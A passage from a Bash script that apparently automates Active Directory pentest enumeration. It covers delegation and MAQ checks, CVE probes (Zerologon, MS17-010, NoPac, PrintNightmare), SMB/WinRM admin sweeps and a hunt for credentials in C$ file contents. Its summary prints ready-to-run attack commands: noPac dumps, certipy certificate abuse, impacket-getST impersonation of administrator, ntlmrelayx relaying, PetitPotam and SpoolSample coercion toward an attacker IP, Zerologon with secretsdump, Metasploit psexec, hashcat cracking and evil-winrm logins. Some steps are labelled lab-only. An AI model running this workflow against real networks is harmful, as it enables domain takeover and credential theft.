        invest "Constrained delegation account(s):"
        echo "$constrained" | while IFS= read -r l; do invest "  $l"; done
        invest "  impacket-getST '${DOMAIN}/${CONSTRAINED_ACCT:-<ACCT>}:${AD_PASS:-<PASS>}' -spn ${CONSTRAINED_SPN:-<SPN>} -impersonate administrator -dc-ip ${DC_IP}"
        result "17" "Constrained Delegation" "INVESTIGATE" "Constrained delegation accounts found"
    else
        ok "No constrained delegation accounts found"
        result "17" "Constrained Delegation" "NOT_VULN" "None found"
    fi
}

check_maq() {
    section "18. Machine Account Quota (MAQ)"
    ldap_gate || { result "18" "Machine Account Quota" "SKIP" "auth failed"; return; }

    local ddir="${OUTDIR}/07-delegation"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    cmd "$NXC ldap ${DC_IP} -u $AD_USER $(_auth_show) -M MAQ"
    KRB5CCNAME="$KRB5CCNAME" $NXC ldap "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        -M MAQ 2>/dev/null | tee "${ddir}/maq.txt"

    local maq_val
    maq_val=$(grep -oiP "(MachineAccountQuota|ms-DS-MachineAccountQuota|MAQ)\s*[=:]\s*\K\d+" \
        "${ddir}/maq.txt" 2>/dev/null | head -1)

    # ldapsearch fallback
    if [[ -z "$maq_val" && ( -n "$AD_PASS" || $KRB_TGT -eq 1 ) ]]; then
        maq_val=$(_ldapsearch -b "${DC_BASE}" "(objectClass=domain)" \
            ms-DS-MachineAccountQuota 2>/dev/null | \
            grep -oP "ms-DS-MachineAccountQuota: \K\d+" | head -1)
    fi

    if [[ -n "$maq_val" ]]; then
        if [[ "$maq_val" -gt 0 ]]; then
            found "MAQ = ${maq_val} — any domain user can create machine accounts"
            invest "RBCD attack viable — see 04-Active-Directory/Attacks/RBCD.md"
            invest "NoPac viable if DC unpatched — see 04-Active-Directory/Attacks/NoPac.md"
            result "18" "Machine Account Quota" "VULNERABLE" "MAQ=${maq_val} — RBCD/NoPac viable"
        else
            ok "MAQ = 0 — machine account creation restricted"
            result "18" "Machine Account Quota" "NOT_VULN" "MAQ=0"
        fi
    else
        invest "MAQ value not found — check ${ddir}/maq.txt manually"
        result "18" "Machine Account Quota" "INVESTIGATE" "MAQ unparseable"
    fi
}

# ════════════════════════════════════════════════════════════════════════════
# GROUP H — QUICK WIN CHECKS
# ════════════════════════════════════════════════════════════════════════════

# Read-only CVE probes via nxc modules — detection only, no exploitation. Dynamic scope
# lets this helper see the caller's pass_flag.
_nxc_vuln_probe() {
    local mod="$1" rid="$2" name="$3" cve="$4"
    local f="${OUTDIR}/08-quick-wins/probe_${mod}.txt"
    cmd "$NXC smb ${DC_IP} -u $AD_USER $(_auth_show) -M ${mod}"
    KRB5CCNAME="$KRB5CCNAME" $NXC smb "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        -M "$mod" 2>/dev/null | tee "$f"
    if grep -qi "not vulnerable" "$f" 2>/dev/null; then
        ok "${name}: not vulnerable (${cve})"
        result "$rid" "$name" "NOT_VULN" "patched (${cve})"
    elif grep -qiE "vulnerable" "$f" 2>/dev/null; then
        found "${name}: VULNERABLE (${cve})"
        result "$rid" "$name" "VULNERABLE" "${cve} — see probe_${mod}.txt"
    else
        ok "${name}: no clear signal (${cve})"
        result "$rid" "$name" "OK" "no clear result — see probe_${mod}.txt"
    fi
}

check_vuln_probes() {
    section "18b. Read-only CVE Probes (zerologon / ms17-010 / smbghost / printnightmare)"
    ldap_gate || { result "25" "Zerologon" "SKIP" "auth failed"; return; }
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    _nxc_vuln_probe zerologon      25 "Zerologon"      "CVE-2020-1472"
    _nxc_vuln_probe ms17-010       26 "MS17-010"       "EternalBlue"
    _nxc_vuln_probe smbghost       27 "SMBGhost"       "CVE-2020-0796"
    _nxc_vuln_probe printnightmare 28 "PrintNightmare" "CVE-2021-34527"
}

check_nopac() {
    section "19. NoPac (CVE-2021-42278/42287)"
    ldap_gate || { result "19" "NoPac" "SKIP" "auth failed"; return; }

    local qdir="${OUTDIR}/08-quick-wins"
    if [[ -z "$NOPAC_SCANNER" ]]; then
        # Detection-only: do NOT auto-run `nxc -M nopac` — that module creates/renames a
        # machine account (active exploitation steps, leaves artifacts). Print it as a
        # manual option instead. §18 MAQ already indicates whether NoPac is even viable.
        invest "NoPac scanner.py not found — detection skipped (kept exam-safe)."
        invest "  Prereq: see §18 Machine Account Quota (MAQ>0 required)."
        invest "  Manual check (⚠ modifies AD — adds a machine account; authorized/lab only):"
        invest "    nxc smb ${DC_IP} -u ${AD_USER} $(_auth_show) -M nopac"
        invest "  Or place the detection-only scanner at ~/tools/noPac/scanner.py and re-run."
        result "19" "NoPac" "INVESTIGATE" "No scanner — check manually (nxc -M nopac modifies AD)"
        return
    fi

    info "Running NoPac scan (scanner.py, detection-only)..."

    if [[ $USE_KERBEROS -eq 1 ]]; then
        cmd "python3 ${NOPAC_SCANNER} ${DOMAIN}/${AD_USER} -k -no-pass -dc-ip ${DC_IP} -use-ldap"
        KRB5CCNAME="$KRB5CCNAME" python3 "${NOPAC_SCANNER}" "${DOMAIN}/${AD_USER}" \
            -k -no-pass -dc-ip "${DC_IP}" -use-ldap 2>/dev/null | tee "${qdir}/nopac.txt"
    elif [[ -n "$AD_PASS" ]]; then
        cmd "python3 ${NOPAC_SCANNER} ${DOMAIN}/${AD_USER}:'${AD_PASS}' -dc-ip ${DC_IP} -use-ldap"
        python3 "${NOPAC_SCANNER}" "${DOMAIN}/${AD_USER}:${AD_PASS}" \
            -dc-ip "${DC_IP}" -use-ldap 2>/dev/null | tee "${qdir}/nopac.txt"
    else
        cmd "python3 ${NOPAC_SCANNER} ${DOMAIN}/${AD_USER} -hashes :${NTLM_HASH} -dc-ip ${DC_IP} -use-ldap"
        python3 "${NOPAC_SCANNER}" "${DOMAIN}/${AD_USER}" \
            -hashes ":${NTLM_HASH}" -dc-ip "${DC_IP}" -use-ldap 2>/dev/null | tee "${qdir}/nopac.txt"
    fi

    if grep -qi "vulnerable" "${qdir}/nopac.txt" 2>/dev/null && \
       ! grep -qi "not vulnerable" "${qdir}/nopac.txt" 2>/dev/null; then
        found "NoPac: DC IS VULNERABLE (CVE-2021-42278 / CVE-2021-42287)"
        local dc_short; dc_short="${DC_FQDN%%.*}"
        invest "  python3 noPac.py '${DOMAIN}/${AD_USER}:${AD_PASS}' -dc-ip ${DC_IP} -dc-host ${dc_short} --impersonate administrator -use-ldap -dump"
        result "19" "NoPac" "VULNERABLE" "DC vulnerable to NoPac — direct DA path"
    elif grep -qi "not vulnerable" "${qdir}/nopac.txt" 2>/dev/null; then
        ok "DC is NOT vulnerable to NoPac (patched)"
        result "19" "NoPac" "NOT_VULN" "Patched"
    else
        invest "NoPac result unclear — review ${qdir}/nopac.txt"
        result "19" "NoPac" "INVESTIGATE" "Unclear output"
    fi
}

check_spooler() {
    section "20. Print Spooler / Coercion Check"
    local qdir="${OUTDIR}/08-quick-wins"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    info "Print Spooler check on DC..."
    cmd "$NXC smb ${DC_IP} -u $AD_USER $(_auth_show) -M spooler"
    KRB5CCNAME="$KRB5CCNAME" $NXC smb "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        -M spooler 2>/dev/null | tee "${qdir}/spooler.txt"

    if grep -qiE "(RUNNING|True)" "${qdir}/spooler.txt" 2>/dev/null; then
        invest "Print Spooler RUNNING on DC — PrinterBug coercion viable"
        invest "  python3 SpoolSample.py ${DC_IP} ${ATTACKER_IP:-<ATTACKER_IP>}"
        result "20" "Print Spooler" "INVESTIGATE" "Spooler running — PrinterBug viable"
    else
        ok "Print Spooler not running on DC"
        result "20" "Print Spooler" "NOT_VULN" "Spooler not running"
    fi

    if [[ $SKIP_COERCER -eq 0 ]] && command -v coercer &>/dev/null && [[ -n "$AD_PASS" ]]; then
        info "Coercer scan (available coercion methods)..."
        cmd "coercer scan -u $AD_USER -p '${AD_PASS}' -d $DOMAIN -t ${DC_IP}"
        coercer scan -u "$AD_USER" -p "$AD_PASS" -d "$DOMAIN" \
            -t "${DC_IP}" 2>/dev/null | tee "${qdir}/coercer_scan.txt" || true
        grep -qiE "(VULNERABLE|available|True)" "${qdir}/coercer_scan.txt" 2>/dev/null && \
            invest "Coercer found coercion methods — see ${qdir}/coercer_scan.txt"
    elif [[ $SKIP_COERCER -eq 1 ]]; then
        ok "Coercer scan skipped (-C flag)"
    fi
}

check_mssql() {
    section "21. MSSQL Discovery"
    local qdir="${OUTDIR}/08-quick-wins"

    info "Searching MSSQL SPNs in AD..."
    if [[ $KRB_TGT -eq 1 ]]; then
        local _dch=(); [[ -n "$DC_FQDN" && "$DC_FQDN" != "$DC_IP" ]] && _dch=(-dc-host "$DC_FQDN")
        cmd "impacket-GetUserSPNs ${DOMAIN}/${AD_USER} -dc-ip ${DC_IP}${_dch:+ -dc-host ${DC_FQDN}} -k -no-pass"
        KRB5CCNAME="$KRB5CCNAME" impacket-GetUserSPNs "${DOMAIN}/${AD_USER}" \
            -dc-ip "${DC_IP}" "${_dch[@]}" -k -no-pass 2>/dev/null | grep -i "MSSQLSvc" | tee "${qdir}/mssql_spns.txt"
    elif [[ -n "$AD_PASS" ]]; then
        cmd "impacket-GetUserSPNs ${DOMAIN}/${AD_USER}:'${AD_PASS}' -dc-ip ${DC_IP}"
        impacket-GetUserSPNs "${DOMAIN}/${AD_USER}:${AD_PASS}" -dc-ip "${DC_IP}" \
            2>/dev/null | grep -i "MSSQLSvc" | tee "${qdir}/mssql_spns.txt"
    else
        cmd "impacket-GetUserSPNs ${DOMAIN}/${AD_USER} -dc-ip ${DC_IP} -hashes :${NTLM_HASH}"
        impacket-GetUserSPNs "${DOMAIN}/${AD_USER}" -dc-ip "${DC_IP}" \
            -hashes ":${NTLM_HASH}" 2>/dev/null | grep -i "MSSQLSvc" | tee "${qdir}/mssql_spns.txt"
    fi

    if [[ -n "$SUBNET" ]]; then
        info "MSSQL sweep across ${SUBNET}..."
        local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
        [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)
        cmd "$NXC mssql ${SUBNET} -u $AD_USER $(_auth_show)"
        KRB5CCNAME="$KRB5CCNAME" $NXC mssql "${SUBNET}" -u "$AD_USER" "${pass_flag[@]}" \
            2>/dev/null | tee "${qdir}/mssql_hosts.txt"
    fi

    local found_any=0
    if [[ -s "${qdir}/mssql_spns.txt" ]]; then
        found "MSSQL instances via SPN:"
        cat "${qdir}/mssql_spns.txt" | while IFS= read -r l; do invest "  $l"; done
        # SPN looks like MSSQLSvc/host.domain:port — pull the host for the connect hint.
        MSSQL_HOST=$(grep -oiE 'MSSQLSvc/[^ :]+' "${qdir}/mssql_spns.txt" 2>/dev/null | head -1 | sed -E 's#.*/##')
        found_any=1
    fi
    if [[ -f "${qdir}/mssql_hosts.txt" ]] && grep -q '\[+\]' "${qdir}/mssql_hosts.txt" 2>/dev/null; then
        found "MSSQL hosts with valid credentials:"
        grep '\[+\]' "${qdir}/mssql_hosts.txt" | while IFS= read -r l; do invest "  $l"; done
        [[ -z "$MSSQL_HOST" ]] && MSSQL_HOST=$(grep '\[+\]' "${qdir}/mssql_hosts.txt" | grep -oP '\d+\.\d+\.\d+\.\d+' | head -1)
        found_any=1
    fi

    if [[ $found_any -eq 1 ]]; then
        invest "Connect: impacket-mssqlclient '${DOMAIN}/${AD_USER}:${AD_PASS:-HASH}@${MSSQL_HOST:-<HOST>}' -windows-auth"
        result "21" "MSSQL Discovery" "INVESTIGATE" "MSSQL instances found"
    else
        ok "No MSSQL instances found"
        result "21" "MSSQL Discovery" "NOT_VULN" "No MSSQL"
    fi
}

check_user_access() {
    section "22. User Access Sweep"
    if [[ -z "$SUBNET" ]]; then
        invest "No -s SUBNET provided — skipping access sweep"
        result "22" "User Access Sweep" "SKIP" "No subnet"
        return
    fi

    local qdir="${OUTDIR}/08-quick-wins"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    info "SMB access sweep across ${SUBNET}..."
    cmd "$NXC smb ${SUBNET} -u $AD_USER $(_auth_show)"
    KRB5CCNAME="$KRB5CCNAME" $NXC smb "${SUBNET}" -u "$AD_USER" "${pass_flag[@]}" \
        2>/dev/null | tee "${qdir}/smb_access.txt"

    info "WinRM access sweep..."
    cmd "$NXC winrm ${SUBNET} -u $AD_USER $(_auth_show)"
    KRB5CCNAME="$KRB5CCNAME" $NXC winrm "${SUBNET}" -u "$AD_USER" "${pass_flag[@]}" \
        2>/dev/null | tee "${qdir}/winrm_access.txt"

    local pwnd
    pwnd=$(grep -iE "\(Pwn3d!\)" "${qdir}/smb_access.txt" 2>/dev/null | \
        grep -oP '\d+\.\d+\.\d+\.\d+' | sort -u || true)

    local winrm_hits
    winrm_hits=$(grep '\[+\]' "${qdir}/winrm_access.txt" 2>/dev/null | \
        grep -oP '\d+\.\d+\.\d+\.\d+' | sort -u || true)

    local _ew_hint
    if [[ $USE_KERBEROS -eq 1 ]]; then
        _ew_hint="KRB5CCNAME=${KRB5CCNAME} evil-winrm -i <HOST_FQDN> -u ${AD_USER} --kerberos"
    elif [[ -n "$NTLM_HASH" ]]; then
        _ew_hint="evil-winrm -i <HOST> -u ${AD_USER} -H ${NTLM_HASH}"
    else
        _ew_hint="evil-winrm -i <HOST> -u ${AD_USER} -p '${AD_PASS}'"
    fi

    if [[ -n "$pwnd" ]]; then
        PWNED_HOST="${PWNED_HOST:-$(echo "$pwnd" | head -1)}"
        found "Pwn3d! (local admin via SMB) on:"
        echo "$pwnd" | while IFS= read -r h; do
            found "  ${h}"
            invest "  ${_ew_hint//<HOST>/${h}}"
        done
        result "22" "User Access Sweep" "VULNERABLE" "Pwn3d! on: $(echo "$pwnd" | tr '\n' ' ')"
    fi

    if [[ -n "$winrm_hits" ]]; then
        invest "WinRM access on:"
        echo "$winrm_hits" | while IFS= read -r h; do invest "  ${_ew_hint//<HOST>/${h}}"; done
        [[ -z "$pwnd" ]] && result "22" "User Access Sweep" "INVESTIGATE" "WinRM: $(echo "$winrm_hits" | tr '\n' ' ')"
    fi

    [[ -z "$pwnd" && -z "$winrm_hits" ]] && {
        ok "No elevated access found via SMB/WinRM sweep"
        result "22" "User Access Sweep" "NOT_VULN" "No Pwn3d/WinRM hits"
    }
}

# ════════════════════════════════════════════════════════════════════════════
# SUMMARY
# ════════════════════════════════════════════════════════════════════════════

# Pass 2 — deep content credential hunt. Reads file CONTENTS across C$ (minus the OS
# tree) looking for cleartext secrets. Heavy/slow, so main() runs it LAST, right before
# the summary, so all other output scrolls by first. Result #24.
check_content_hunt() {
    section "23. Deep Content Credential Hunt (C\$)"
    ldap_gate || { result "24" "Content Hunt" "SKIP" "auth failed"; return; }
    if [[ -z "$AD_PASS" && -z "$NTLM_HASH" && $USE_KERBEROS -eq 0 ]]; then
        result "24" "Content Hunt" "SKIP" "no usable auth"; return
    fi

    local qdir="${OUTDIR}/05-shares/content-hunt"; mkdir -p "$qdir"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    # Exclude the OS tree (huge/binary/useless to grep). Windows.old hives are binary and
    # already caught by the §14 filename index, so excluding Windows here loses nothing.
    local excl='Windows,Program Files,Program Files (x86),ProgramData'
    local creds_re='(?i)(password|passwd|pwd\s*=|cpassword|secret|api[_-]?key|connectionstring|BEGIN (RSA|OPENSSH|DSA|EC) PRIVATE KEY)'
    local outfile="${qdir}/content_hunt.txt"
    : > "$outfile"

    local -a unique_targets
    mapfile -t unique_targets < <(_spider_targets)

    info "Deep content credential hunt across ${#unique_targets[@]} host(s) on C\$ (reads file contents — slow)..."
    local host
    for host in "${unique_targets[@]}"; do
        info "  content hunt → ${host}:C\$"
        cmd "$NXC smb $host -u $AD_USER $(_auth_show) --smb-timeout 15 --spider C\$ --exclude-dirs '${excl}' --depth 8 --content --only-files --regex '${creds_re}'"
        KRB5CCNAME="$KRB5CCNAME" $NXC smb "$host" -u "$AD_USER" "${pass_flag[@]}" --smb-timeout 15 \
            --spider 'C$' --exclude-dirs "$excl" --depth 8 --content --only-files \
            --regex "$creds_re" 2>/dev/null | tee -a "$outfile"
    done

    local hits
    hits=$(grep -ciE 'password|passwd|cpassword|secret|private key|api[_-]?key|connectionstring' "$outfile" 2>/dev/null); hits=${hits:-0}
    if [[ "$hits" -gt 0 ]]; then
        found "Possible cleartext secrets in file contents (${hits} match line(s)) — review ${outfile}"
        result "24" "Content Hunt" "INVESTIGATE" "Potential cleartext creds — see content-hunt/content_hunt.txt"
    else
        ok "No cleartext credential patterns matched in file contents"
        result "24" "Content Hunt" "OK" "No content matches"
    fi
}

print_summary() {
    local sum_file="${OUTDIR}/summary.txt"
    local kerofile="${OUTDIR}/04-credentials/kerberoast_hashes.txt"
    local asrepfile="${OUTDIR}/04-credentials/asrep_hashes.txt"

    {
    echo ""
    echo "${SEP}"
    echo "  AD ENUMERATION SUMMARY — ${DOMAIN}  (DC: ${DC_IP})"
    echo "  Target: ${TARGET_IP}   User: ${DOMAIN_SHORT}\\${AD_USER}"
    echo "  Completed: $(date)"
    echo "${SEP}"

    local -a found_list=() invest_list=() clean_list=()
    for entry in "${RESULTS[@]}"; do
        IFS='|' read -r _n name status detail <<< "$entry"
        case "$status" in
            VULNERABLE)  found_list+=("  [!] ${name}: ${detail}") ;;
            INVESTIGATE) invest_list+=("  [?] ${name}: ${detail}") ;;
            OK|NOT_VULN) clean_list+=("  [-] ${name}: ${detail}") ;;
            SKIP)        clean_list+=("  [X] ${name}: SKIP — ${detail}") ;;
        esac
    done

    [[ ${#found_list[@]}  -gt 0 ]] && { echo ""; echo "  ── CRITICAL FINDINGS ──────────────────────────"; printf '%s\n' "${found_list[@]}"; }
    [[ ${#invest_list[@]} -gt 0 ]] && { echo ""; echo "  ── INVESTIGATE ─────────────────────────────────"; printf '%s\n' "${invest_list[@]}"; }
    [[ ${#clean_list[@]}  -gt 0 ]] && { echo ""; echo "  ── CLEAN / NOT FOUND ───────────────────────────"; printf '%s\n' "${clean_list[@]}"; }

    # Suggested next steps
    local -a steps=()
    for entry in "${RESULTS[@]}"; do
        IFS='|' read -r _n name status detail <<< "$entry"
        [[ "$status" != "VULNERABLE" && "$status" != "INVESTIGATE" ]] && continue
        case "$name" in
            "NoPac")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("NoPac: python3 noPac.py '${DOMAIN}/${AD_USER}:${AD_PASS:-HASH}' -dc-ip ${DC_IP} -dc-host ${DC_FQDN%%.*} --impersonate administrator -use-ldap -dump")
                ;;
            "ADCS")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("ADCS ESC: certipy-ad req -u ${AD_USER}@${DOMAIN} -p '${AD_PASS:-HASH}' -dc-ip ${DC_IP} -ca '${ADCS_CA:-<CA_NAME>}' -template '${ADCS_TEMPLATE:-<TEMPLATE>}' -upn administrator@${DOMAIN}")
                ;;
            "Kerberoasting")
                steps+=("Kerberoast: hashcat -m 13100 ${kerofile} /usr/share/wordlists/rockyou.txt")
                ;;
            "AS-REP Roasting")
                steps+=("AS-REP: hashcat -m 18200 ${asrepfile} /usr/share/wordlists/rockyou.txt")
                ;;
            "Unconstrained Delegation")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("Unconstrained: Rubeus monitor on compromised host + PetitPotam coerce DC auth")
                ;;
            "Machine Account Quota")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("RBCD: impacket-addcomputer → impacket-rbcd write → impacket-getST -impersonate administrator")
                ;;
            "Network Discovery")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("SMB Relay: impacket-ntlmrelayx -tf ${OUTDIR}/01-network/relay_targets.txt -smb2support")
                ;;
            "User Access Sweep"|"Credential Validation")
                if [[ "$status" == "VULNERABLE" ]]; then
                    if [[ $USE_KERBEROS -eq 1 ]]; then
                        steps+=("Direct access: KRB5CCNAME=${KRB5CCNAME} evil-winrm -i ${PWNED_HOST:-<PWND_HOST_FQDN>} -u ${AD_USER} --kerberos")
                    elif [[ -n "$NTLM_HASH" ]]; then
                        steps+=("Direct access: evil-winrm -i ${PWNED_HOST:-<PWND_HOST>} -u ${AD_USER} -H ${NTLM_HASH}")
                    else
                        steps+=("Direct access: evil-winrm -i ${PWNED_HOST:-<PWND_HOST>} -u ${AD_USER} -p '${AD_PASS}'")
                    fi
                fi
                ;;
            "SYSVOL GPP")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("GPP: gpp-decrypt '${GPP_CPASS:-<CPASSWORD_HASH>}'")
                ;;
            "MSSQL Discovery")
                steps+=("MSSQL: impacket-mssqlclient '${DOMAIN}/${AD_USER}:${AD_PASS:-HASH}@${MSSQL_HOST:-<HOST>}' -windows-auth")
                ;;
            "Constrained Delegation")
                # ACCT/SPN captured from findDelegation output; cred is the one we used.
                if [[ -n "$AD_PASS" ]]; then
                    steps+=("Constrained deleg: impacket-getST '${DOMAIN}/${CONSTRAINED_ACCT:-${AD_USER}}:${AD_PASS}' -spn ${CONSTRAINED_SPN:-<SPN>} -impersonate administrator -dc-ip ${DC_IP}")
                elif [[ -n "$NTLM_HASH" ]]; then
                    steps+=("Constrained deleg: impacket-getST '${DOMAIN}/${CONSTRAINED_ACCT:-${AD_USER}}' -hashes :${NTLM_HASH} -spn ${CONSTRAINED_SPN:-<SPN>} -impersonate administrator -dc-ip ${DC_IP}")
                else
                    steps+=("Constrained deleg: impacket-getST '${DOMAIN}/${CONSTRAINED_ACCT:-${AD_USER}}' -k -no-pass -spn ${CONSTRAINED_SPN:-<SPN>} -impersonate administrator -dc-ip ${DC_IP}")
                fi
                ;;
            "Print Spooler")
                steps+=("Coercion: python3 PetitPotam.py -u ${AD_USER} -p '${AD_PASS:-HASH}' -d ${DOMAIN} ${ATTACKER_IP:-<ATTACKER_IP>} ${DC_IP}")
                ;;
            "Zerologon")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("Zerologon: cve-2020-1472 exploit resets the DC machine password (DESTRUCTIVE — lab only), then impacket-secretsdump -just-dc ${DOMAIN}/'${DC_FQDN%%.*}\$'@${DC_IP} -no-pass")
                ;;
            "MS17-010")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("MS17-010: msfconsole -q -x 'use exploit/windows/smb/ms17_010_psexec; set RHOSTS ${DC_IP}' (lab only)")
                ;;
            "PrintNightmare")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("PrintNightmare: CVE-2021-34527 PoC (e.g. cube0x0/CVE-2021-1675) to load a DLL as SYSTEM (lab only)")
                ;;
            "SMBGhost")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("SMBGhost: CVE-2020-0796 LPE/RCE PoC — can BSOD the target (lab only)")
                ;;
            "LAPS")
                [[ "$status" == "VULNERABLE" ]] && \
                steps+=("LAPS: read the cleartext from 02-ldap/laps_*.txt, then evil-winrm -i <HOST> -u Administrator -p '<LAPS_PW>'")
                ;;
        esac
    done

    if [[ ${#steps[@]} -gt 0 ]]; then
        echo ""
        echo "  ── SUGGESTED NEXT STEPS ─────────────────────────"
        local i=1
        for s in "${steps[@]}"; do
            printf "  %d. %s\n" "$i" "$s"
            (( i++ ))
        done
    fi

    echo ""
    echo "  Output: ${OUTDIR}/"
    if [[ $KRB_TGT -eq 1 && -n "$KRB5CCNAME" ]]; then
        echo ""
        echo "  ── KERBEROS TICKET (Pass-the-Ticket) ────────────────"
        echo "  Ccache : ${KRB5CCNAME}"
        echo "  Export : export KRB5CCNAME=${KRB5CCNAME}"
        echo "  Use    : impacket-* / nxc -k / smbclient -k / evil-winrm --kerberos"
    fi
    echo "${SEP}"
    } | tee "$sum_file"
}

# ════════════════════════════════════════════════════════════════════════════
# PRE-FLIGHT — Connectivity & DNS (runs before any enumeration)
# ════════════════════════════════════════════════════════════════════════════

# Sync the local clock to the DC. Takes an optional epoch (seconds) — when the caller
# already parsed a DC time via smb2-time, pass it here and we set the clock directly
# (`date -s`) from that single authoritative value instead of re-measuring over NTP.
#
# Why: ntpdate/chronyd measure skew live over NTP (UDP/123, which traverses ligolo) and
# that round-trip-timing measurement proved unreliable through a pivot in testing — two
# separate runs against the same DC produced two different multi-hour "skew" figures
# (neither real; smb2-time showed near-zero actual skew both times), and whichever step
# ntpdate then applied left the shell session in a state that broke nmap's internal
# scan-timing engine for the rest of that run: `--host-timeout` on later nmap calls
# (e.g. check_credentials' port pre-scan) stopped firing, and the scan hung indefinitely
# instead of aborting at its cap. A direct `date -s` from the already-parsed smb2-time
# value is one authoritative set with no live round-trip measurement, so it doesn't
# trigger that failure mode. ntpdate/chronyd remain as a fallback only for the case
# where smb2-time gave us no time to set from at all (no epoch passed) — know that path
# carries the same risk this comment describes.
#
# The `sleep 2` after a successful step is deliberate, not padding: even with a direct
# `date -s` (no live NTP measurement), a large step can still race the very next
# process that starts right after it — nmap's own elapsed-time math (now − its start)
# landed deeply negative in testing when check_credentials' port pre-scan launched too
# close to the step, which made nmap treat the scan as already past --host-timeout and
# skip the target instantly with zero ports found, rather than hang. A couple of
# seconds here gives the stepped clock and any kernel-side NTP/adjtimex state a moment
# to settle before anything timing-sensitive runs next.
# Returns 0 on a successful sync. Callers print their own context message.
_sync_clock_to_dc() {
    local epoch="$1"
    if [[ -n "$epoch" ]]; then
        sudo date -u -s "@${epoch}" >/dev/null 2>&1 && { sleep 2; return 0; }
    fi
    command -v ntpdate &>/dev/null && sudo ntpdate -u "${DC_IP}" >/dev/null 2>&1 && { sleep 2; return 0; }
    command -v chronyd &>/dev/null && sudo chronyd -q "server ${DC_IP} iburst" >/dev/null 2>&1 && { sleep 2; return 0; }
    return 1
}

preflight_check() {
    section "PRE-FLIGHT: Connectivity & DNS Verification"
    local pdir="${OUTDIR}/00-validation"
    local preflight_fail=0

    # ── DC reachability ──────────────────────────────────────────────────────
    info "Testing DC reachability (${DC_IP}) on ports 88, 389, 445..."
    local dc_reachable=0
    local open_port=""
    for port in 88 389 445; do
        if timeout 3 bash -c ">/dev/tcp/${DC_IP}/${port}" 2>/dev/null; then
            dc_reachable=1; open_port="$port"; break
        fi
    done

    if [[ $dc_reachable -eq 1 ]]; then
        ok "DC ${DC_IP} is reachable (port ${open_port} open)"
    else
        warn_block "DC UNREACHABLE — ALL ENUMERATION WILL FAIL" \
            "Cannot reach ${DC_IP} on ports 88 (Kerberos), 389 (LDAP), or 445 (SMB)." \
            "" \
            "Check the following before continuing:" \
            "  1. VPN / network tunnel is active" \
            "  2. DC IP is correct  (-i ${DC_IP})" \
            "  3. Firewall is not blocking your traffic"
        preflight_fail=1
    fi

    # ── DC FQDN discovery ────────────────────────────────────────────────────
    info "Discovering DC FQDN via SRV record (_ldap._tcp.${DOMAIN})..."
    local srv_out; srv_out=$(nslookup -type=SRV "_ldap._tcp.${DOMAIN}" "${DC_IP}" 2>/dev/null)
    local fqdn
    fqdn=$(echo "$srv_out" | grep -oP "svr hostname = \K[^\s.]+" | head -1)
    [[ -z "$fqdn" ]] && \
        fqdn=$(echo "$srv_out" | grep -oP "service = \d+ \d+ \d+ \K\S+" | head -1 | sed 's/\.$//')

    if [[ -n "$fqdn" ]]; then
        [[ "$fqdn" != *"."* ]] && fqdn="${fqdn}.${DOMAIN}"
        DC_FQDN="$fqdn"
        ok "DC FQDN discovered: ${DC_FQDN}"
        _configure_krb5
    else
        # PTR fallback
        fqdn=$(host "${DC_IP}" "${DC_IP}" 2>/dev/null | grep "domain name pointer" \
            | awk '{print $NF}' | sed 's/\.$//' | head -1)
        if [[ -n "$fqdn" ]]; then
            DC_FQDN="$fqdn"
            ok "DC FQDN (PTR fallback): ${DC_FQDN}"
            _configure_krb5
        else
            warn_block "DC FQDN UNKNOWN — BLOODHOUND & KERBEROS ATTACKS AT RISK" \
                "Could not resolve a DC FQDN from DNS or PTR record." \
                "BloodHound collection and impacket Kerberos tools may fail." \
                "" \
                "If you know the DC hostname, add it manually now:" \
                "  echo '${DC_IP}  <DC_FQDN>' | sudo tee -a /etc/hosts" \
                "Then re-run the script."
            DC_FQDN="${DC_IP}"
            preflight_fail=1
        fi
    fi

    # ── Local resolution check & auto-fix ────────────────────────────────────
    if [[ "$DC_FQDN" != "$DC_IP" ]]; then
        if getent hosts "$DC_FQDN" &>/dev/null; then
            ok "Local resolution: '${DC_FQDN}' resolves correctly"
        else
            if grep -qF "$DC_FQDN" /etc/hosts 2>/dev/null; then
                warn_block "DNS CONFLICT IN /etc/hosts" \
                    "'${DC_FQDN}' is listed in /etc/hosts but still does not resolve." \
                    "There may be a duplicate or conflicting entry." \
                    "" \
                    "Inspect and fix:" \
                    "  grep '${DC_FQDN}' /etc/hosts" \
                    "  sudo nano /etc/hosts"
                preflight_fail=1
            else
                info "Injecting '${DC_IP}  ${DC_FQDN}' into /etc/hosts (requires sudo)..."
                if echo "${DC_IP}  ${DC_FQDN}" | sudo tee -a /etc/hosts >/dev/null 2>&1; then
                    ok "/etc/hosts updated — '${DC_FQDN}' now resolves to ${DC_IP}"
                else
